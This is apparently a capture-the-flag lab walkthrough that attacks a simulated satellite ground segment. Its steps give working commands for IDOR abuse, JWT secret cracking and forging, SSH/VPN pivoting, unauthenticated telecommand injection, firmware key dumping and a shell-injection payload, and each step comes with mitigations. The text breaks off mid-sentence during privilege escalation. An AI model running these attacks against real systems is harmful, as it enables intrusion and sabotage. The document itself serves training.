# DARK APOGEE — Full Walkthrough

One continuous engagement, external web app to fleet-wide satellite command authority. This is
the single-file edition of the eight guides in [`solution/`](solution/); each section below is
the corresponding `solution/NN_*.md` file, kept in sync with it. See [README.md](README.md) for
setup and architecture, and [CONTRACT.md](CONTRACT.md) for the exact IPs/ports/credentials this
walkthrough assumes.

**Chain:** IDOR → VPN pivot → unauthenticated telecommand → firmware key recovery → fleet key
reuse → relay command injection + cron privesc → isolated-satellite control → contact-window forgery.

## Contents

1. [00: Access & Tools](#00_access_and_tools)
2. [01: Ground Segment Breach](#01_ground_segment_breach)
3. [02: VPN Pivot & Jump Host](#02_vpn_pivot_and_jump_host)
4. [03: Satellite Alpha — Recon & Injection](#03_satellite_alpha_recon_and_injection)
5. [04: Key Recovery & Fleet Reuse](#04_key_recovery_and_fleet_reuse)
6. [05: Relay Injection & Privilege Escalation](#05_relay_injection_and_privesc)
7. [06: Bravo & Charlie Pivot](#06_bravo_charlie_pivot)
8. [07: Contact Window Hijack](#07_contact_window_hijack)

---

<a id="00_access_and_tools"></a>

# 00: Access & Tools

> Read this before any other guide. It sets your starting position, your access level, and the
> toolkit you drive the whole engagement from.

## Objective

Understand where the attacker sits at the start of DARK APOGEE, what is and is not reachable
from there, and how to use the Kali attack box.

---

## Your starting position

You begin as an **external, unauthenticated internet user**. The only lab host you can reach is
the public edge:

| Reachable at start | From |
|---|---|
| `ops-portal` — http://localhost:8090 | your browser / the Kali box on `edge` |
| `ovpn-gateway` — UDP `localhost:1194` | after you have a VPN profile |

Everything else — `groundnet`, `satnet`, the satellites, the relay, the scheduler — is behind
networks you cannot route to yet. **Pivoting is the whole engagement.** Each act hands you the
access the next one needs:

```
edge  ──(Act I: IDOR → VPN profile + creds)──▶  groundnet
groundnet ──(Act II: SSH jump-host)──────────▶  satnet
satnet ──(Act II: relay injection + privesc)─▶  relay-bravo-net / relay-charlie-net
```

---

## The attacker machine

The `attacker` container is a full **Kali Linux** host on the `edge` network
(`172.28.0.10`), with a real XFCE desktop in your browser over noVNC — no local tooling needed:

```
http://localhost:6080/vnc.html
```

Open a terminal there (Applications → Terminal, or `xfce4-terminal`). Everything in the
walkthrough runs from this box unless a guide says otherwise.

### Installed toolkit

Recon / web: `nmap`, `gobuster`, `ffuf`, `whatweb`, `sqlmap`, `hydra`, `jwt_tool`,
`burpsuite` (Community, on the desktop). Capture: `wireshark`, `tcpdump`, `tshark`,
`python3-scapy`. Crypto: `python3-pycryptodome`, `hashcat`, `john`. Pivot:
`proxychains4`, `chisel`, `openvpn`, `openssh-client`, `socat`, `netcat`, `curl`.

### The CCSDS toolkit — `~/ccsds.py`

A single module is shipped to the attacker's home directory. Every guide imports from it:

```python
from ccsds import build_tc, decode_tm                 # plaintext path (sat-alpha)
from ccsds import derive_key, build_tc_enc, decode_tm_enc   # encrypted path (bravo/charlie)
```

- `build_tc(seq, fn_code, args=b"")` → a complete, valid CCSDS telecommand (header, timestamp,
  CRC). No auth — the satellite asks for none.
- `decode_tm(raw)` → a dict decoding one telemetry packet; `.sat` tells you which spacecraft
  (`alpha`/`bravo`/`charlie`) sent it, from the APID.
- `derive_key(passphrase)` → the 16-byte AES key the firmware derives (PBKDF2-HMAC-SHA256).
- `build_tc_enc(key, seq, fn, args)` / `decode_tm_enc(key, raw)` → the AES envelope used by the
  encrypted fleet nodes (bravo, charlie).

Confirm it imports:

```bash
python3 -c "import ccsds; print('build_tc:', ccsds.build_tc(1,0x03).hex())"
```
```
build_tc: 186400c0...<header+ts+crc>...
```

---

## The fleet dashboard

`fleet-ops` at **http://localhost:8080** is the operators' live view of the whole fleet. You do
not need it to complete any act — but it is where every action you take shows up on screen:
telemetry charts, the relay-topology panel, the contact-window light, and a scrolling event log.
Keep it open on a second monitor while you work; it is the recording of the engagement.

> The dashboard is the *operator's* console and is legitimately provisioned with the fleet key,
> so it can render bravo/charlie telemetry. The vulnerability you will exploit is that the same
> key is **reused across the fleet and extractable from alpha's firmware** — not that operators
> hold it.

---

## Function code reference

| Code | Name | Arguments |
|------|------|-----------|
| `0x01` | `SWITCH_POWER` | `rail (1B)`, `state (1B: 0=OFF, 1=ON)` |
| `0x02` | `SET_MODE` | `mode (1B: 0=NOMINAL, 1=SAFE, 2=EMERGENCY)` |
| `0x03` | `RESET` | *(none)* |
| `0x04` | `MEMORY_DUMP` | `address (4B big-endian)`, `length (2B big-endian)` |
| `0x05` | `DISABLE_SAFE_MODE` | *(none)* |

---

## Next Step

→ [01: Ground Segment Breach](#01_ground_segment_breach): enumerate the operations portal
and pull the VPN package out of a ticket that is not yours.

---

<a id="01_ground_segment_breach"></a>

# 01: Ground Segment Breach

> **Position:** external, unauthenticated, on the `edge` network. You have not been told what's
> running where — that's the point. Goal: find the ground-ops web app, register, and walk out
> with the VPN handover on a support ticket that is not yours.

## Objective

Discover the ground segment's external footprint from nothing, enumerate the web app you find,
register a normal account on it, then recover the VPN handover on a ticket that does **not**
belong to you, via an Insecure Direct Object Reference (IDOR). The handover is two plain-text
files, not an archive: a notes file whose body names a second URL, which you fetch next.

---

## Background

The portal is the boring internal ticketing tool every ground-ops team runs. Any visitor can
self-register. Regular users see only their own tickets in the UI. That UI restriction is the
trap: the *routes* behind it never check ownership, only that you are logged in as *somebody*.

---

## Steps

Run everything below from the Kali box (http://localhost:6080/vnc.html, open a terminal) unless
noted. Nothing here assumes you already know a URL or route that recon itself wouldn't have
handed you — that is the whole point of doing it in this order.

### 1. Discover what's actually reachable

You're on `edge`. Find out who else is:

```bash
nmap -sn 172.28.0.0/24
```
```
Nmap scan report for 172.28.0.1
Nmap scan report for 172.28.0.20
Nmap scan report for 172.28.0.30
Nmap scan report for <this host> (172.28.0.10)
Nmap done: 256 IP addresses (4 hosts up) scanned in ...
```

Two other hosts. Port-scan each:

```bash
nmap -p- -sV -T4 172.28.0.20
nmap -sU -p1194 172.28.0.30
```
```
172.28.0.20: 8090/tcp open  http    Werkzeug httpd 3.1.9 (Python 3.11.18)
172.28.0.30: 1194/udp open|filtered openvpn
```

`172.28.0.20:8090` is a web app (a Flask/Werkzeug dev server, by the banner). `172.28.0.30` is an
OpenVPN endpoint with nothing to talk to yet — no profile, no certs. The web app comes first.

### 2. Fingerprint and enumerate it

```bash
whatweb http://172.28.0.20:8090
```
```
http://172.28.0.20:8090 [302 Found] ... RedirectLocation[/login], Title[Redirecting...], Werkzeug[3.1.9]
http://172.28.0.20:8090/login [200 OK] ... PasswordField[password], Title[Log in · Ground Station Ops]
```

The root redirects to `/login` — everything here needs a session. Rather than guess routes,
brute-force them:

```bash
gobuster dir -u http://172.28.0.20:8090/ -w /usr/share/dirb/wordlists/common.txt -q
```
```
admin                (Status: 302) [Size: 199] [--> /login]
login                (Status: 200) [Size: 2178]
logout                (Status: 302) [Size: 199] [--> /login]
register              (Status: 200) [Size: 2202]
```

Four real routes, found blind: `/login`, `/register`, `/logout`, and — worth remembering —
`/admin`, which exists and currently bounces you to `/login` with no session. Nothing here found
a bare `/tickets` (there isn't one; ticket pages are numeric and a wordlist won't guess numbers —
you'll find those from inside the app once you have a session).

### 3. Register and log in (one consistent account, start to finish)

Pick a username/password and **reuse the exact same ones** in every command below — this is
the single most common way to trip over this step: registering one account, then pasting a
*different* placeholder username into a later `curl` command. Use a cookie jar so the session
carries across requests:

```bash
curl -s -c cookies.txt -d 'username=attacker1&password=Attacker#1' \
  http://172.28.0.20:8090/register -o /dev/null -w 'register: HTTP %{http_code}\n'

curl -s -c cookies.txt -b cookies.txt -d 'username=attacker1&password=Attacker#1' \
  http://172.28.0.20:8090/login -o /dev/null -w 'login: HTTP %{http_code}\n'
```

Both print `HTTP 302` (a successful redirect to the dashboard). Then confirm the cookie jar
actually got a session — this is the check that catches a bad login *before* step 5 downloads
the wrong thing and you spend time puzzling over it there instead:

```bash
grep -q '	session	' cookies.txt && echo "session cookie present — logged in" \
  || echo "NO session cookie — login failed, do not continue"
```

If that prints `NO session cookie`, the username/password in the two curl calls above don't
match what's in the database (you registered one account and are logging in as another, or a
typo), **or** you're pointed at the wrong host/port. Fix that before step 4 — everything past
this point depends on `cookies.txt` actually holding a valid session.

### 4. Browse as a normal user — notice the ID scheme

A brand-new account has no tickets yet, so file one first — that's also your first real
authenticated POST against the app:

```bash
curl -s -b cookies.txt -d 'subject=test&body=test' http://172.28.0.20:8090/tickets/new \
  -o /dev/null -w 'HTTP %{http_code}\n'
curl -s -b cookies.txt http://172.28.0.20:8090/ | grep -o '/tickets/[0-9][0-9]*' | sort -u
```
```
HTTP 302
/tickets/1051
```

Your own ticket landed in the **1050s** — a small sequential integer. That is the tell a careful
reviewer would have caught before touching any tool: if yours is 1051, what is at **1000**?

### 5. Test the IDOR

Still using the *same* `cookies.txt` — ownership is never checked, only that you are logged in
as *somebody*:

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/1000
```

Ticket **1000** belongs to the `ops-admin` account and is a VPN-provisioning ticket with a
notes attachment. The UI would never show it to you; the route serves it anyway.

### 6. Pull the notes attachment, then the file it names

There is no archive here on purpose — every hop is plain text, so you can `cat` each one and
see exactly what you got instead of trusting an opaque binary blob:

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/1000/attachment -o notes.txt
file notes.txt
cat notes.txt
```

It should say `ASCII text`, and the body looks like this:

```
Ground network access - handover notes

VPN profile is a second attachment on this same ticket - fetch it next, same session:
  /tickets/1000/attachment/groundnet-access.ovpn

Pivot box:  ops_svc / Apogee#2027!
Reachable from inside groundnet once the tunnel is up.
```

If `file` instead says `HTML document text`, or `cat` shows a page with
`Redirecting... <a href="/login">` rather than the notes above, that's the portal's
login-redirect page, not the real file — `cookies.txt` doesn't hold a valid session. Go back to
step 3: log in again with the *same* username/password you registered with, re-check the
`grep session cookies.txt` test, and only then re-run this step.

Once `notes.txt` reads correctly, pull the second file it named (same cookie jar, same
session — this is still the IDOR, just a second hop of it):

```bash
curl -s -b cookies.txt \
  http://172.28.0.20:8090/tickets/1000/attachment/groundnet-access.ovpn \
  -o groundnet-access.ovpn
file groundnet-access.ovpn      # ASCII text — again, nothing binary to go wrong
head -5 groundnet-access.ovpn
```

`groundnet-access.ovpn` is a working OpenVPN client profile (embedded CA/cert/key,
`remote 172.28.0.30 1194 udp` — the same endpoint step 1's nmap found with nothing to say to it).
`notes.txt` gave you the jump-host credentials. You will find the jump-host's address yourself
once you are inside `groundnet` (next guide).

---

## The decoy: cracking and forging an admin JWT (a dead end for the real objective)

Step 2's gobuster run already told you `/admin` exists. The session that guards it is a JWT in
the `session` cookie, signed HS256 — and HS256 is only as strong as its secret. Rather than
being handed that secret, recover it the way a real assessment would: a small dictionary of
common/default JWT secrets, fed to `jwt_tool`'s crack mode against your own (legitimate) token:

```bash
printf '123456\nsecret\npassword\nchangeme\nadmin\njwtsecret\nyour-256-bit-secret\n' > secrets.txt
TOKEN=$(awk '/session/{print $7}' cookies.txt)
jwt_tool "$TOKEN" -C -d secrets.txt
```
```
[+] changeme is the CORRECT key!
You can tamper/fuzz the token contents (-T/-I) and sign it using:
python3 jwt_tool.py [options here] -S hs256 -p "changeme"
```

Cracked. Now forge an `ops-admin` token with it — tamper the `role` claim and re-sign with the
recovered secret:

```bash
jwt_tool "$TOKEN" -S hs256 -p "changeme" -I -pc role -pv admin
```
```
[+] eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<tampered-body>.<new-signature>
```

Use that forged token and `/admin` opens (ticket-volume stats, the user list):

```bash
curl -s --cookie "session=<the forged token above>" http://172.28.0.20:8090/admin -o /dev/null -w "%{http_code}\n"
```
```
200
```

**But `/admin` neither serves nor links either handover file.** They're reachable *only* through
the IDOR on ticket 1000, with any valid session — the one you already had before you ever
cracked anything. The lesson: a partial win (cracking a secret, forging a role) is not the
objective by itself — keep enumerating what the win actually unlocks.

---

## Vulnerability

- **IDOR (primary):** `GET /tickets/<id>`, `/tickets/<id>/attachment`, and
  `/tickets/<id>/attachment/<file>` all authorize on *authentication*, never on *ownership*.
  Sequential IDs make enumeration trivial.
- **Secrets in a ticket:** a working VPN profile and plaintext jump-host credentials sitting in
  a support attachment.
- **Weak JWT (secondary):** HS256 with a guessable secret lets anyone mint an admin session.
- **Unauthenticated route discovery:** every route that matters (`/login`, `/register`,
  `/admin`) is findable with a stock wordlist in seconds — no inside knowledge required.

## Mitigation

| Control | Fix |
|---|---|
| Object-level authz | Check `ticket.owner == session.user` (or an explicit grant) on every ticket route |
| Non-enumerable IDs | Use UUIDs / unguessable tokens for ticket references |
| Secret handling | Never store credentials or live VPN profiles in tickets; use a secrets manager + short-lived, per-user profiles |
| JWT signing | Strong random secret (or asymmetric keys); reject `alg:none`; rotate |

## Real-World Parallel

**Viasat KA-SAT / AcidRain (2022):** initial access to the KA-SAT management segment came
through a misconfigured VPN appliance, from which attackers reached the modem-management network
and pushed destructive updates to ~10,000 terminals across Europe. The pattern here — a
ground-segment web asset leaking the key to the internal network — is the same opening move.

## Next Step

→ [02: VPN Pivot & Jump Host](#02_vpn_pivot_and_jump_host): bring up the VPN, find and SSH
the jump host, and pivot into `satnet`.

---

<a id="02_vpn_pivot_and_jump_host"></a>

# 02: VPN Pivot & Jump Host

> **Position:** you hold `groundnet-access.ovpn` and `ops_svc` / `Apogee#2027!`, both from guide
> 01. Goal: get onto `groundnet`, SSH the jump host, and turn it into your route into `satnet`.
> Every step below is written assuming you've never done this exact pivot before — each one
> says what you should see, and what to do if you see something else.

## Objective

Bring up the OpenVPN tunnel, locate and log into the dual-homed `jump-host`, and open a SOCKS
pivot so your Kali tools can reach the `satnet` segment where the fleet lives.

---

## Background

The VPN profile drops you onto `groundnet` (172.28.1.0/24). Nothing on the satellite network is
reachable from there directly — but the `jump-host` has a second NIC on `satnet`. That is the
textbook pivot box: own it, and its second leg becomes your road in.

A heads-up before you start: three of the steps below (the VPN connect, the SOCKS pivot, and
the host-key prompt) either print almost nothing or ask you a yes/no question you might not be
expecting. None of that means something's broken — it's exactly why each one has an explicit
"what you should see" and a "how to tell it actually worked" check.

---

## Steps

### 1. Bring up the tunnel — with a log you can actually read

`openvpn ... --daemon` on its own writes its connection log nowhere you can see — if the
handshake fails, you'd have zero information. Always give it an explicit `--log` file:

```bash
openvpn --config groundnet-access.ovpn --daemon --log ovpn-client.log
sleep 3
grep -E "Initialization Sequence Completed|AUTH_FAILED|TLS Error" ovpn-client.log
```

You want to see exactly this line (nothing else matters as much):

```
2026-12-01 21:29:18 Initialization Sequence Completed
```

That line — not just a `tun0` interface existing — is the real proof the tunnel is up: OpenVPN
creates the `tun0` device early, before the handshake even finishes, so `ip addr show tun0`
alone can look fine while the tunnel itself never actually came up. If you see `AUTH_FAILED` or
`TLS Error` instead, your `.ovpn` file is wrong or stale — re-pull it from guide 01's step 6 and
try again (`pkill openvpn` first so the old attempt isn't still holding the interface).

Confirm it for real by reaching something on the other side of the tunnel:

```bash
ip addr show tun0 | grep inet          # your tunnel IP, 10.8.0.x/24
ping -c2 172.28.1.10                   # the jump host, across the tunnel
```
```
inet 10.8.0.2/24 brd 10.8.0.255 scope global tun0
64 bytes from 172.28.1.10: icmp_seq=1 ttl=63 time=0.26 ms
```

If that `ping` times out even though `Initialization Sequence Completed` printed, something
else is blocking the route — re-check `ovpn-client.log` for a `PUSH_REPLY` line mentioning
`route 172.28.1.0` (it should be there; if it isn't, the server-side push failed and this is
worth reporting, not something you did wrong).

### 2. Find the jump host

```bash
nmap -sn 172.28.1.0/24
```
```
Nmap scan report for 172.28.1.1
Nmap scan report for 172.28.1.10
Nmap scan report for 172.28.1.254
Nmap done: 256 IP addresses (3 hosts up) scanned in ...
```

Three hosts, not one — don't let that throw you. `.1` is the VPN gateway's own inside leg,
`.254` is the network's own router/gateway address, and `.10` is the one actual target. Narrow
it down by what's actually running something interesting:

```bash
nmap -Pn -p 22 172.28.1.1-20
```
```
Nmap scan report for 172.28.1.10
PORT   STATE SERVICE
22/tcp open  ssh
```

`172.28.1.10` is the jump host — the only host on `groundnet` running SSH.

### 3. SSH in

```bash
ssh ops_svc@172.28.1.10
```

**The very first time**, before it even asks for a password, you'll see this:

```
The authenticity of host '172.28.1.10 (172.28.1.10)' can't be established.
ED25519 key fingerprint is SHA256:...
Are you sure you want to continue connecting (yes/no/[fingerprint])?
```

This is completely normal — SSH has never talked to this host before and is asking you to
trust its key. Type `yes` and press enter. *Then* it asks for the password:

```
ops_svc@172.28.1.10's password:
```

Type `Apogee#2027!` (it won't echo anything to the screen — that's normal too) and press enter.
You land on a shell prompt on the pivot box. Confirm its second leg:

```bash
ip -4 addr | grep inet
```
```
inet 172.28.1.10/24 ...      # groundnet
inet 172.28.2.5/24  ...      # satnet  ← the way in
```

Two addresses on two different subnets — that second one is why this box matters.

### 4. Open a SOCKS pivot into satnet

Log back out to your Kali shell (`exit` or a new terminal) for this step. SSH's `-D` flag turns
the connection itself into a SOCKS5 proxy — the cleanest pivot, no files uploaded anywhere.

```bash
ssh -f -N -D 1080 ops_svc@172.28.1.10
```

You'll get the password prompt again (same as step 3 — type `Apogee#2027!`), and then —
**this is the part that looks broken but isn't** — the command prints nothing at all and just
returns you to your prompt. `-f` backgrounds it and `-N` means "don't run a remote command," so
silence is the correct, successful outcome. Verify it's actually there instead of trusting the
silence:

```bash
ss -ltnp | grep 1080
```
```
LISTEN 0 128 127.0.0.1:1080 0.0.0.0:* users:(("ssh",pid=...))
```

If that line isn't there, the `ssh -D` command above didn't actually start (wrong password,
typo in the IP) — rerun it and watch for an error this time instead of assuming silence means
success.

Now point `proxychains4` at it. **This step has one easy-to-miss gotcha**: Kali's
`/etc/proxychains4.conf` ships with `strict_chain` active and a leftover default entry
(`socks4 127.0.0.1 9050`, meant for Tor) still in the proxy list. `strict_chain` requires
*every* proxy in that list to work, in order — so if you just append your own entry underneath
that dead Tor line, every proxied command will fail (silently, no obvious error) because the
chain never gets past the first, non-existent hop. Disable that line, don't just add to it:

```bash
sed -i 's/^socks4.*9050/#&/' /etc/proxychains4.conf
grep -q 'socks5 127.0.0.1 1080' /etc/proxychains4.conf || \
  echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf
tail -4 /etc/proxychains4.conf
```
```
# defaults set to "tor"
#socks4 	127.0.0.1 9050

socks5 127.0.0.1 1080
```

Sanity-check the pivot itself before trying anything bigger — one plain request through it:

```bash
proxychains4 -q curl -s -o /dev/null -w 'HTTP %{http_code}\n' http://172.28.2.30:8080/
```
```
HTTP 200
```

If that prints `HTTP 000` instead, the Tor entry above wasn't actually disabled (check
`grep 9050 /etc/proxychains4.conf` — it must show a `#` in front) or the SOCKS listener from
the `ss -ltnp` check above isn't actually running.

> Prefer `chisel` instead of SSH `-D`? `scp chisel ops_svc@172.28.1.10:/tmp/`, run a reverse
> SOCKS back to a `chisel server --reverse` on Kali. Either way you end up with the same kind
> of SOCKS proxy onto `satnet`. Note raw-socket spoofing (Act III) is **not** proxyable through
> either method — that step runs from a satnet host directly.

### 5. Map satnet through the pivot

Scan the *specific* hosts you already have reason to care about, not the whole `/24` — every
address nmap probes through this pivot is a full SOCKS round-trip over SSH, and a blind sweep of
all 256 addresses can sit for several minutes with no output, which feels exactly like a hang
even though it's just slow:

```bash
proxychains4 -q nmap -Pn -sT -p 7000,7001,8088,8099,9001,8080 \
  172.28.2.5,10,11,12,20,30
```
```
172.28.2.5   (jump-host itself)               — all 6 probed ports closed
172.28.2.10  (sat-alpha)                      — all 6 probed ports closed (it's UDP-only, see below)
172.28.2.11  8099/tcp open  (contact-scheduler)
172.28.2.12  (ephemeris-feed)                 — all 6 probed ports closed (also UDP-only)
172.28.2.20  8088/tcp open  (ground-relay API)
172.28.2.30  8080/tcp open  (fleet-ops dashboard)
```

`sat-alpha` and `ephemeris-feed` correctly show nothing open on a **TCP** scan — their only
real services are UDP (the satellite's TM downlink and TC uplink on 7000/7001, and the
ephemeris feed's own UDP traffic). You'll reach those with the CCSDS tooling in the next guide,
not with nmap. You now see the fleet's ground segment. `sat-bravo` and `sat-charlie` are nowhere
on `satnet` at all — reaching them is Act II's payoff, a few guides from now.

---

## Vulnerability

- Credentials and a live VPN profile recovered in Act I grant real network access.
- Password SSH auth on a dual-homed pivot with no MFA and no network segmentation between the
  VPN user and the internal pivot.
- A single host bridging the operator network and the satellite network with no host-based
  firewalling.

## Mitigation

| Control | Fix |
|---|---|
| MFA on remote access | Certificate + second factor for VPN and SSH; no reusable passwords |
| Pivot hardening | No general-purpose dual-homed jump boxes; bastions with session recording and allow-lists |
| Segmentation | The operator VPN should not terminate adjacent to the satellite control plane |

## Real-World Parallel

Flat ground-segment networks where one compromised operator workstation or VPN endpoint reaches
mission-control systems is a recurring finding in space-sector assessments and the mechanism
behind several SATCOM intrusions.

## Next Step

→ [03: Satellite Alpha — Recon & Injection](#03_satellite_alpha_recon_and_injection): sniff
`sat-alpha`'s plaintext telemetry and inject unauthenticated telecommands.

---

<a id="03_satellite_alpha_recon_and_injection"></a>

# 03: Satellite Alpha — Recon & Injection

> **Position:** a shell on `jump-host` (satnet `172.28.2.5`), your foothold on the satellite
> network. Target: `sat-alpha` at `172.28.2.10` — TM broadcast on `172.28.2.255:7000`, TC uplink
> on `172.28.2.10:7001`.

## Objective

Sniff `sat-alpha`'s **plaintext** telemetry, then inject **unauthenticated** telecommands to
prove it accepts commands from any source on the network.

---

## Background

`sat-alpha` is the legacy node: it transmits CCSDS telemetry in the clear and accepts
telecommands with no authentication, no source check, and no sequence validation — exactly like
ORBITAL-EXPLOIT's ISS. CCSDS UDP does not traverse your TCP SOCKS pivot, so you run this from
the jump-host foothold, which is actually on `satnet`. The toolkit is shipped at `/opt/ccsds.py`
(or `scp ~/ccsds.py ops_svc@172.28.1.10:/tmp/` from Kali). Plain UDP sockets are enough — no raw
sockets, no scapy.

```bash
ops_svc@jump-host:~$ cd /opt        # ccsds.py is here
```

---

## Steps

### 1. Sniff plaintext telemetry

```bash
python3 - <<'EOF'
import socket
from ccsds import decode_tm
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 7000))          # alpha broadcasts here on satnet
for _ in range(6):
    raw, src = s.recvfrom(4096)
    d = decode_tm(raw)
    print(src[0], d.get("sat"), d.get("stream"), {k: d[k] for k in d if k in
          ("mode_name","battery_soc","lat","lon","alt")})
EOF
```
```
172.28.2.10 alpha HK  {'mode_name': 'NOMINAL', 'battery_soc': 87}
172.28.2.10 alpha POS {'lat': 44.7, 'lon': -139.6, 'alt': 399.4}
172.28.2.10 alpha ATT {}
...
```

Telemetry is readable with no key. `decode_tm` reads the APID and tells you it is `alpha`.

### 2. Confirm the TC uplink takes orders from anyone

Send a `RESET` (`0x03`, no args) straight at the uplink:

```bash
python3 - <<'EOF'
import socket
from ccsds import build_tc
TARGET = ("172.28.2.10", 7001)
pkt = build_tc(seq=1, fn_code=0x03)        # RESET
socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(pkt, TARGET)
print("sent RESET:", pkt.hex())
EOF
```

Watch `fleet-ops` (http://localhost:8080) → alpha console and the event log: a `RESET` lands,
no credentials involved.

### 3. Drive it — cut a power rail, force EMERGENCY

```bash
python3 - <<'EOF'
import socket
from ccsds import build_tc
T = ("172.28.2.10", 7001)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.sendto(build_tc(2, 0x01, bytes([0, 0])), T)   # SWITCH_POWER rail 0 OFF
s.sendto(build_tc(3, 0x02, bytes([2])),     T)   # SET_MODE EMERGENCY
s.sendto(build_tc(4, 0x05),                 T)   # DISABLE_SAFE_MODE
print("sent power-off + emergency + disable-safe")
EOF
```

On the dashboard: alpha's rail 0 tile flashes OFF, its mode badge flips to EMERGENCY, battery
SOC begins to drain faster — all from an unauthenticated foothold. Restore it any time with a
`RESET` (step 2) or from the dashboard.

---

## Vulnerability

- **No downlink confidentiality:** telemetry is plaintext; anyone on the segment reads full
  spacecraft state.
- **No command authentication:** the TC uplink executes any well-formed CCSDS packet from any
  source — no signature, no source allow-list, no replay/sequence check.

## Mitigation

| Control | Standard |
|---|---|
| Command authentication | HMAC-SHA256 per packet (CCSDS SDLS) |
| Downlink encryption | Encrypt TM payloads (CCSDS SDLS) |
| Source allow-list | Accept TC only from registered ground stations |
| Sequence/replay window | Reject out-of-window sequence counters; rate-limit |

## Real-World Parallel

**Turla APT (2015):** operators injected uplink commands to commercial VSAT satellites simply by
transmitting valid-format commands on the right band — no authentication required.

## Next Step

→ [04: Key Recovery & Fleet Reuse](#04_key_recovery_and_fleet_reuse): dump alpha's
firmware memory, recover the key passphrase, and derive the key the whole fleet shares.

---

<a id="04_key_recovery_and_fleet_reuse"></a>

# 04: Key Recovery & Fleet Reuse

> **Position:** jump-host foothold on `satnet`, able to command `sat-alpha` (guide 03). Goal:
> read a secret out of alpha's firmware and realise it unlocks the *entire fleet*.

## Objective

Use the `MEMORY_DUMP` telecommand to read the key passphrase out of `sat-alpha`'s firmware
memory at address `0x2000`, then derive the AES key — the **same key** `sat-bravo` and
`sat-charlie` use, because the fleet ships one firmware build.

---

## Background

`MEMORY_DUMP` (`fn_code 0x04`, args = 4-byte address + 2-byte length) makes the satellite
unicast the requested memory range straight back to whoever asked. Alpha is plaintext, so the
reply comes back readable. The firmware stores the key passphrase at **`0x2000`** (16 bytes).

The dashboard's **Key Provisioning** panel is the tell you could have spotted first: all three
satellites list the identical `key_id` **`FW-2024-R1`**. One key id across the fleet means one
key across the fleet.

---

## Steps

### 1. Dump 16 bytes at 0x2000 and read the reply

The satellite replies to the socket that sent the command, so bind one socket and both send and
receive on it:

```bash
cd /opt
python3 - <<'EOF'
import socket, struct
from ccsds import build_tc
TARGET = ("172.28.2.10", 7001)
args = struct.pack(">IH", 0x2000, 16)          # address=0x2000, length=16
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind(("0.0.0.0", 54044))                      # fixed source port to catch the unicast reply
s.settimeout(3)
s.sendto(build_tc(seq=10, fn_code=0x04, args=args), TARGET)
dump, src = s.recvfrom(4096)
print("raw :", dump.hex())
print("ascii:", dump.decode(errors="replace"))
EOF
```
```
raw : 52336c61792d54727573742d32303234
ascii: R3lay-Trust-2024
```

There it is: the firmware key passphrase, **`R3lay-Trust-2024`**.

### 2. Derive the fleet AES key

The firmware turns that passphrase into an AES-128 key with PBKDF2-HMAC-SHA256 (salt
`DARKAPOGEE-SALT`, 100000 iterations). `derive_key()` does exactly the same:

```bash
python3 -c "from ccsds import derive_key; print(derive_key('R3lay-Trust-2024').hex())"
```
```
2e73da74d46488973118a08f689d7624
```

That 16-byte key is what bravo and charlie encrypt their telemetry and *require* on their
telecommand uplink. You now hold it — recovered from the weakest node in the fleet.

### 3. Why this is fleet-wide

Every satellite image bakes in the same `SAT_KEY_PASSPHRASE`. Alpha simply happens to leak it
(plaintext downlink + `MEMORY_DUMP`). Bravo and charlie never transmit it in the clear — they
don't have to, because alpha did it for them. Same passphrase → same `derive_key()` output →
same AES key on all three.

---

## Vulnerability

- **Firmware key exposure:** a secret readable via an unauthenticated `MEMORY_DUMP`.
- **Fleet-wide key reuse:** one passphrase derives one key for the whole constellation, so the
  weakest node's compromise is the whole fleet's compromise.
- **Static KDF parameters:** fixed salt + null IV make the derivation and encryption
  deterministic and replayable.

## Mitigation

| Control | Fix |
|---|---|
| Per-satellite keys | Unique key material per spacecraft; no shared firmware secret |
| No key in readable memory | Store keys in an HSM / secure element; never serve them via a command |
| Lock down MEMORY_DUMP | Authenticate + authorize diagnostics; forbid reads of key regions |
| Per-message IV + rotation | Random IVs, authenticated encryption (AES-GCM), scheduled rekey |

## Real-World Parallel

**Turla APT (2015)** relied on static, reused satellite-uplink keys across many hijacked links —
recover it once, reuse it widely. The same "one key, whole fleet" failure is the heart of Act II.

## Next Step

→ [05: Relay Injection & Privilege Escalation](#05_relay_injection_and_privesc): you have the key, but
bravo and charlie aren't on this network. Take the one box that is — `ground-relay` — via
command injection and a writable root cron.

---

<a id="05_relay_injection_and_privesc"></a>

# 05: Relay Injection & Privilege Escalation

> **Position:** satnet foothold, fleet key in hand (guide 04). Target: `ground-relay` —
> diagnostics API at `172.28.2.20:8088`. Goal: code execution on the one box legged into every
> satellite network, then root.

## Objective

Exploit an unsanitised command-injection bug in the relay's `/diagnostics/ping` endpoint to get
low-privilege code execution, then escalate to **root** via a world-writable script run by root
cron. Root on this box means a route to `sat-bravo` and `sat-charlie`.

---

## Background

`ground-relay` is the single container on `satnet`, `relay-bravo-net`, and `relay-charlie-net`
at once. Own it and the isolated satellites are suddenly reachable. Its HTTP API is TCP, so you
can hit it through your SOCKS pivot from Kali (`proxychains4 curl …`) or directly with `curl`
from the jump-host. Examples below use the jump-host.

---

## Steps

### 1. Recon the API

```bash
curl -s http://172.28.2.20:8088/status | python3 -m json.tool
```
```json
{"relay": "ground-relay", "compromised": false,
 "routes": [{"name": "bravo", "network": "relay-bravo-net", "reachable": false},
            {"name": "charlie", "network": "relay-charlie-net", "reachable": false}]}
```

The relay knows bravo and charlie exist but reports them unreachable — same as you. There is
also a `POST /diagnostics/ping`.

### 2. Prove the command injection

The ping endpoint shells out with the `host` value concatenated straight into the command:

```bash
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping \
  -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; id"}' | python3 -m json.tool
```
```
"output": "PING 127.0.0.1 ... 1 packets transmitted ...\nuid=1000(relaysvc) gid=1000(relaysvc) groups=1000(relaysvc)\n"
```

`id` ran. You have code execution — as the low-privilege `relaysvc` user.

### 3. Escalate to root via the writable root cron

The relay runs `/opt/relay/sync.sh` as **root every minute** (via `/etc/cron.d/relay-sync`), and
